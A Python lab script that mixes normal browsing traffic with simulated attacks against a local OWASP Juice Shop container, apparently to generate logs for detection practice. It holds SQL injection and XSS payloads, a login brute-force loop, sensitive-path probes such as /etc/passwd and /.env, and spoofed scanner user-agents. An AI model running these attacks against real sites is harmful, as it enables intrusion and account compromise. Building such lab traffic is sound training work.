"""
Genera trafico normal y ataques de laboratorio contra OWASP Juice Shop
(una app vulnerable a proposito, corriendo en tu propio Docker).

Solo apunta a TARGET (por defecto el contenedor juice-shop de este compose).
"""
import os
import time
import random
import requests

TARGET = os.getenv("TARGET", "http://juice-shop:3000").rstrip("/")
ATTACK_PROB = float(os.getenv("ATTACK_PROB", "0.06"))

NORMAL_UAS = ["Mozilla/5.0 (Windows NT 10.0; Win64; x64) Chrome/120.0",
              "Mozilla/5.0 (X11; Linux x86_64) Firefox/121.0"]
SCANNER_UAS = ["sqlmap/1.7.2", "Nikto/2.5.0", "python-requests/2.31.0"]

BROWSE = ["/", "/rest/products/search?q=", "/rest/products/search?q=apple",
          "/api/Products", "/api/Challenges", "/rest/admin/application-version"]
SQLI = ["' OR 1=1--", "admin'--", "' OR '1'='1", "') OR 1=1--"]
XSS = ["<script>alert(1)</script>", "<img src=x onerror=alert(1)>", "<iframe src=javascript:alert(1)>"]
PROBES = ["/ftp", "/ftp/acquisitions.md", "/.env", "/admin", "/etc/passwd",
          "/rest/admin/application-configuration", "/api/Users", "/.git/config"]


def get(path, ua, params=None):
    try:
        requests.get(TARGET + path, headers={"User-Agent": ua}, params=params, timeout=10)
    except requests.RequestException:
        pass


def login(email, password, ua):
    try:
        requests.post(TARGET + "/rest/user/login",
                      json={"email": email, "password": password},
                      headers={"User-Agent": ua}, timeout=10)
    except requests.RequestException:
        pass


def wait_for_target():
    print(f"Esperando a Juice Shop en {TARGET} ...", flush=True)
    while True:
        try:
            if requests.get(TARGET, timeout=5).status_code == 200:
                print("Juice Shop listo.", flush=True)
                return
        except requests.RequestException:
            pass
        time.sleep(3)


def normal_browse():
    get(random.choice(BROWSE), random.choice(NORMAL_UAS))


def attack_sqli():
    ua = random.choice(SCANNER_UAS)
    print("[ataque] SQL injection en login", flush=True)
    for payload in random.sample(SQLI, k=len(SQLI)):
        login(payload, "x", ua)
        time.sleep(0.2)


def attack_bruteforce():
    ua = random.choice(SCANNER_UAS)
    print("[ataque] fuerza bruta de login", flush=True)
    for i in range(random.randint(25, 50)):
        login("admin@juice-sh.op", f"pass{i}", ua)
        time.sleep(0.1)


def attack_xss():
    ua = random.choice(SCANNER_UAS)
    print("[ataque] XSS en busqueda", flush=True)
    for payload in XSS:
        get("/rest/products/search", ua, params={"q": payload})
        time.sleep(0.2)


def attack_probe():
    ua = random.choice(SCANNER_UAS)
    print("[ataque] escaneo de rutas", flush=True)
    for p in PROBES:
        get(p, ua)
        time.sleep(0.2)


def main():
    wait_for_target()
    attacks = [attack_sqli, attack_bruteforce, attack_xss, attack_probe]
    while True:
        if random.random() < ATTACK_PROB:
            random.choice(attacks)()
        else:
            normal_browse()
        time.sleep(random.uniform(2, 6))


if __name__ == "__main__":
    main()
